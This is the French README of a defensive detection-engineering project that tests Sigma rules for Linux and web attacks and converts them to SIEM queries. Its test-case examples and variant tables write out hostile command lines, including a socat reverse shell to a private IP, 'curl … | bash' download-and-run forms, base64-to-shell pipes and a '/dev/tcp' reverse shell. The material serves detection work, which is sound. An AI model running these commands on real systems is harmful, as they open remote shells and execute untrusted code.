# detection-as-code

![CI](https://github.com/ilyes-benkhadra/detection-as-code/actions/workflows/ci.yml/badge.svg)
![Règles](https://img.shields.io/badge/r%C3%A8gles%20Sigma-22-blue)
![ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-18%20techniques-red)

> Des règles de détection Linux et web écrites en **Sigma**, traitées comme du code :
> chaque règle a ses cas de test, la CI refuse une règle non testée, et les requêtes
> **Splunk** et **Elastic** sont générées automatiquement.

*English summary: a detection engineering pipeline. 22 Sigma rules for Linux hosts and
web servers, each with true-positive and true-negative test events, a small Sigma
evaluation engine to run them in CI, automatic conversion to Splunk SPL, Elastic Lucene
and ES|QL, and an auto-generated MITRE ATT&CK coverage map.*

## Pourquoi ce projet

Dans un SOC, une règle de détection qui n'a jamais été testée est une règle à laquelle
on ne peut pas faire confiance : soit elle ne se déclenche pas le jour de l'attaque, soit
elle noie les analystes sous les faux positifs. Le *detection-as-code* applique aux
règles les pratiques du développement logiciel : versionnement, revue, tests
automatiques et déploiement par la CI.

J'ai écrit ces règles à partir de ce que j'ai observé en lab pendant mon projet SOC
d'école (Wazuh + Security Onion) : SQLi sur Juice Shop, Log4Shell sur Solr, reverse
shells, persistance. La règle sur les traces Log4Shell *déjà substituées* vient d'un
constat de terrain : Log4j réécrit `${jndi:...}` dans son propre journal, donc chercher
« jndi » ne trouve rien.

## Ce que fait le dépôt

```text
rules/            22 règles Sigma (Linux processus, fichiers, SSH, web, applications Java)
tests/cases/      pour chaque règle : événements qui DOIVENT et NE DOIVENT PAS la déclencher
dac/engine.py     moteur qui exécute une règle Sigma sur un événement JSON (via pySigma)
dac/cli.py        dac validate | test | convert | coverage | hunt
samples/          scénario d'intrusion complet pour la démonstration
docs/             carte de couverture ATT&CK + calque ATT&CK Navigator
```

```mermaid
flowchart LR
    A[Règle Sigma<br/>+ cas de test] --> B{CI GitHub Actions}
    B --> C[dac validate<br/>métadonnées, ATT&CK]
    B --> D[dac test<br/>VP / VN]
    B --> E[dac coverage --check]
    B --> F[dac convert]
    F --> G[Splunk SPL]
    F --> H[Elastic Lucene]
    F --> I[ES/QL]
```

## Démarrage rapide

```bash
python -m venv .venv && source .venv/bin/activate
pip install -e ".[dev]"

dac test                                   # tableau vrais positifs / vrais négatifs
dac convert -o build                       # requêtes SIEM dans build/
dac hunt samples/scenario-intrusion.jsonl  # rejoue une intrusion complète
```

## Démonstration : une intrusion reconstituée

`samples/scenario-intrusion.jsonl` contient 20 événements d'une attaque fictive (plus un
peu de trafic normal). `dac hunt` en sort 14 alertes, dans l'ordre chronologique, qui
racontent l'attaque de bout en bout :

| Heure | Gravité | Alerte | ATT&CK |
| --- | --- | --- | --- |
| 01:58 | medium | Scanner de vulnérabilités (Nikto) | T1595.002 |
| 02:00 | high | Brute force SSH depuis une même adresse (corrélation) | T1110.001 |
| 02:03 | high | Injection SQL dans l'URL | T1190 |
| 02:05 | high | Commande système passée à un webshell | T1505.003 |
| 02:05 | high | Reverse shell bash via /dev/tcp | T1059.004 |
| 02:06 | high | Stabilisation du shell avec pty.spawn | T1059.006 |
| 02:06 | medium | Recherche de binaires SUID | T1083 |
| 02:07 | medium | Script téléchargé et exécuté (curl \| sh) | T1105 |
| 02:09 | high | Bit SUID posé sur un fichier | T1548.001 |
| 02:10 | low | Création d'un compte local | T1136.001 |
| 02:10 | medium | Clé SSH ajoutée (authorized_keys) | T1098.004 |
| 02:10 | medium | Persistance cron (processus + fichier) | T1053.003 |
| 02:11 | high | Effacement de l'historique | T1070.003 |

Les deux événements légitimes (navigation normale, `ls` d'un utilisateur) ne déclenchent
rien.

## Comment une règle est testée

Chaque règle `rules/.../X.yml` a un fichier `tests/cases/X.yml` :

```yaml
match:        # doivent déclencher la règle
  - {Image: /usr/bin/socat, CommandLine: "socat TCP:192.168.22.171:4444 EXEC:/bin/bash"}
no_match:     # ne doivent PAS la déclencher (usages légitimes proches)
  - {Image: /usr/bin/socat, CommandLine: "socat TCP-LISTEN:8080,fork TCP:127.0.0.1:3000"}
```

Les vrais négatifs sont choisis pour être **proches** de l'attaque (un `socat` de
redirection de port, un `crontab -l`, un `chmod 755`) : c'est là que naissent les faux
positifs en production. Les règles de corrélation (brute force) se testent sur une série
d'événements horodatés avec les alertes attendues.

Les vrais positifs couvrent aussi les **variantes** d'une même attaque, car une règle trop
littérale se rate pour un détail d'écriture :

| Règle | Forme évidente | Variantes également testées |
| --- | --- | --- |
| Téléchargement exécuté | `curl … \| bash` | `\| /bin/bash`, `\| sudo -E bash -`, `bash <(curl …)`, `bash -c "$(curl …)"` |
| Base64 exécuté | `base64 -d \| bash` | `base64 -d\|bash`, `\| /bin/bash`, `\| sudo -n sh` |
| Bit SUID | `chmod 4755`, `chmod u+s` | `chmod 04755`, `chmod u+xs`, `chmod u=rwxs` |

Le moteur (`dac/engine.py`) parcourt l'arbre de conditions produit par pySigma et gère
les modificateurs courants : `contains`, `startswith`, `endswith`, `all`, `re`, `cidr`,
`cased`, `exists`, comparaisons numériques, `1 of`, `all of`, `not`, mots-clés plein
texte et corrélations `event_count` avec `group-by` et fenêtre glissante.

## Couverture

Voir [docs/coverage.md](docs/coverage.md), générée depuis les tags des règles. Le fichier
[docs/attack-navigator-layer.json](docs/attack-navigator-layer.json) s'ouvre dans
[ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/) (« Open Existing
Layer » → « Upload from local »).

## Limites connues (et assumées)

- **Une ligne de commande se contourne** : `/usr/bin/s\ocat`, une copie renommée de
  `nc`, ou une variable d'environnement passent sous la plupart des règles processus.
  C'est pour ça qu'on superpose des détections (processus, fichier, réseau).
- **`curl … | bash` tapé dans un terminal** crée deux processus séparés, `curl …` et `bash` :
  aucune ligne de commande ne contient le tube. La règle voit la forme complète seulement
  quand un shell la reçoit en argument (`sh -c '…'` : cron, SSH, webshell).
- **`bash -i >& /dev/tcp/...` tapé dans un shell déjà ouvert** ne crée aucun processus :
  seule une sonde réseau (Suricata, Zeek) le voit.
- **Lucene ne gère pas tous les motifs regex** et ES|QL ne gère pas les mots-clés plein
  texte : `dac convert` le signale au lieu de produire une requête fausse.
- Le moteur sert aux tests, pas à la production : un SIEM fait l'exécution réelle.

## Ajouter une règle

1. Écrire `rules/<catégorie>/<nom>.yml` (titre, description, ATT&CK, faux positifs).
2. Écrire `tests/cases/<nom>.yml` avec au moins un vrai positif et des vrais négatifs
   proches.
3. `dac test && dac coverage` puis ouvrir une pull request : la CI fait le reste.

## Pistes

- Conversion et validation automatique vers **Wazuh** (`wazuh-logtest` dans la CI).
- Règles Windows (Sysmon) : LSASS, RDP, PowerShell encodé.
- Rejouer des journaux réels capturés en lab (voir le projet `purple-team-lab`).

## Licence

MIT
